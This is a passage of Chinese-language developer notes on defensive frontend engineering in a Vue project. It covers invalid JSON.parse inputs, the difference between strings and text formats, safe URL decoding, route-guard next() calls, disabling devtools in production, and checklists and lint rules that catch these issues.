  JSON.parse('{"a":function(){}}')  // 失败：不能有函数
  JSON.parse('{"a":NaN}')           // 失败：NaN 不是 JSON 数字
  JSON.parse('{"a":Infinity}')      // 失败：Infinity 不是 JSON 数字
  JSON.parse('{"a":01}')            // 失败：不允许前导零
  JSON.parse('{"a":1.}')            // 失败：数字格式不合法
  JSON.parse('{"a":+1}')            // 失败：不允许 +1
  JSON.parse('{"a":1} extra')       // 失败：JSON 后面有多余内容
  JSON.parse('"\\x41"')             // 失败：JSON 字符串不支持 \x 转义
```  


#### 文本格式  
文本格式和字符串是一样的吗？
"文本格式"和"字符串"不是同一个概念，但在很多场景下关系很近。   
+ 字符串：一种数据类型/值,比如`JavaScript`里的'{"a":1}'、'hello'、'123'。它是一串字符。  
+ 文本格式：一种用字符来表示数据的约定/规则，比如`JSON、CSV、XML`、纯文本、`Markdown`。它规定了字符怎么排列才表示什么数据。  

```javascript
 '{"a":1}'
```  
这是一个字符串，同时它也是**一段`JSON`文本**，符合`JSON`这种文本格式。  
但字符串不一定是某种文本格式：  
```javascript
  'hello'
```  
它是字符串，但不是合法`JSON`文本（作为`JSON`文档时;`JSON.parse('"hello"')`）才是`JSON`字符串文本）。  

再比如：  
```javascript
  '{"a":1}'
```  
+ 从类型看：它是字符串。  
+ 从格式看：它是`JSON`文本。  
+ `JSON.parse`的第一个参数`text`要求的是**字符串**，而这个字符串的内容通常需要符合**`JSON`文本格式**。

> 总结：  
> **文本格式通常由字符串来承载；字符串是数据类型，文本格式是内容规则**。 
> "文本格式就是字符串的意思吗？"——不是，但文本格式的数据通常以字符串形式存在和传输。  



#### 什么是`schema`校验？  

`schema`,它的核心含义可以概括为**一种用于描述事物结构、组织或框架的抽象蓝图或模型**。  


### 总结 
出现这些问题的原因，核心不在于“个人知识点太单薄”，而在于这个项目**缺少了前端工程化中至关重要的“防御层”和“规范层”**。

> 关键不是"知识储备够不够"，而是：**我能不能把"不知道"变成可发现、可拦截、可复盘**的机制。  

一个人写代码，很容易陷入“能跑就行”的惯性，而 `JSON.parse` 不兜底、`next()` 遗漏、`devtools` 未关闭这些问题，恰恰是“运行时侥幸”的典型症状——它们平时不报错，但在边界输入或特定路径下就会直接导致白屏或安全暴露。  
结合以上遇到的具体问题，梳理一下**如何系统性地提升**，以及**如何在项目层面建立防护**。  
你列出的每一个点，背后都对应着一个可被规范化的工程维度：  
+ `JSON.parse` 与 `decodeURIComponent` 无 `try/catch`：这是信任了外部输入。`JSON.parse` 遇到非法 `JSON` 会直接抛出 `SyntaxError` 并中断执行；`decodeURIComponent` 遇到格式错误的百分号编码（尤其是双重编码后的 %25...）会抛出 `URIError`，这正是白屏的常见元凶。  
+ `URL` 编码一次/两次不一致：这是缺少统一的编码契约。双重编码通常发生在“已经编码的 URL 被再次 `encodeURIComponent`”的场景，结果 `%` 被编码成 `%25`，服务端或前端解码时对不上。  
+ `router.beforeEach` 分支缺 `next()`：这是控制流覆盖不全。`Vue Router` 官方明确要求 `next` 在每条逻辑路径上严格调用一次，遗漏会导致导航永久挂起，页面卡住。  
+ `Vue.config.devtools = true` 留在生产代码中：这是环境配置未分离。生产环境应关闭 `DevTools`，否则会暴露内部状态和调试钩子，扩大攻击面。  

保障系统，可以从三个动作入手：  
（1）建立"边界与错误"的默认反射  
写任何涉及外部数据或解析的代码时，先问自己：“如果输入是坏的、空的、重复的，会发生什么？” 对于 `JSON.parse`，养成 `try/catch` + 结构校验的习惯；对于解码，可以封装一个安全解码函数，失败时回退到原始值或默认值，而不是让异常冒泡到顶层。这不是“知识点多”，而是防御性编程的肌肉记忆。
（2） 用“路由守卫清单化”对抗分支遗漏  
`beforeEach` 里分支多时，靠肉眼检查 `next()` 极易出错。两个实操方法： 

+ 统一使用  `return` 风格：现代 `Vue Router` 更推荐 `return false` / `return true` / `return '/path'` 而非 `next()`，减少遗漏点。 
+ **每个分支结束时显式收口**：如果必须用 `next()`，在每个 `if/else`、`try/catch`、`switch` 的末尾都加上 `return next()`，并加日志验证“`guard end`”是否每条路径都触达。  
（3） 把“环境意识”刻进习惯  
任何调试配置（`devtools`、`productionTip`、`debug`、`silent`）都不应该硬编码在业务源码里。正确做法是在入口文件用 `process.env.NODE_ENV` 条件包裹，或利用构建工具（`Vue CLI / Vite`）的生产模式自动关闭。代码里看到裸写的 `Vue.config.xxx = true`，就应该警觉。

**知识储备决定"下限"，工程机制决定"上限"**。 
**把"我不知道"变成"我可以验证"**  
**建立"领域检查清单"，而不是依赖记忆**  
不需要记住所有坑，但可以针对高频风险领域列清单：
  + 数据解析：`JSON.parse`、`decodeURIComponent`、`localStorage`读取——>是否`try/catch`+结构检验？
  + 路由：传参用对象还是字符串?编码责任方是谁?`beforeEach`每条分支是否`next/return`?  
  + 环境配置：`devtools`、`debug`、`productionTip`是否被`NODE_ENV`包裹？  
  + 外部输入：`URL`参数、接口返回、用户输入——>是否做了兜底？  
  清单不需要多，但每次 `Code Review` 和自测都过一遍。清单就是“外部记忆”。  
**用工具和流程兜底，弥补个人盲区**  
  + 单元测试：针对`safeJsonParse`、路由守卫、编码函数写用例，覆盖非法输入、双重编码、缺`next`的分支。
  + `E2E/冒烟测试`：关键路径跳转跑一遍，白屏类问题很容易暴露。
  + `ESlint/自定义规则：`禁止裸`JSON.parse`、禁止源码硬编码`devtools=true`、要求`beforeEach`分支收口（至少用lint提醒）。  
  + 构建产物扫描：上线前 grep `devtools`、`debug`、`console.log`。  
  + `code Review`清单：把"编码责任方""异常兜底""环境开关"列为必查项。  

这些机制的意义是：**即使你不知道某个坑，工具和流程也会替你问一句"这里安全吗"？ **  
**每次踩坑后沉淀成"项目规则"**  
发现`Vue Router`会自动编码，不要只停留在"我知道了"。把它写成项目规范：  

> 路由传参统一用对象形式并传原始值；只有手动拼接字符串时才调用 `encodeURIComponent；`读取时统一 `safeDecode`。  
再比如：  
> 所有`JSON.parse`必须走`safeJsonParse`；所有`beforeEach`分支必须显式`return next()`或`return false/true/path`。  

坑 → 规则 → 封装/测试/审查项，这样同一个坑不会踩第二次，团队新人也不需要靠“知识储备够”来避免    
**不要用“全知”要求自己**

前端框架的隐式行为很多，文档也不会把所有边界讲透。“报错才知道”是正常的起点，但成熟的做法是：报错一次，就把它变成一条检查项或一个安全封装。知识储备可以慢慢补，但防御性编程习惯、验证习惯、清单和自动化，才是让你在知识盲区下也不容易出大问题的东西。  

> **知识不够确实会踩坑，但工程体系能让坑在造成白屏之前被拦住。** 你不需要知道所有坑，你需要知道“哪些地方容易有坑，以及怎么让它们暴露出来”。   

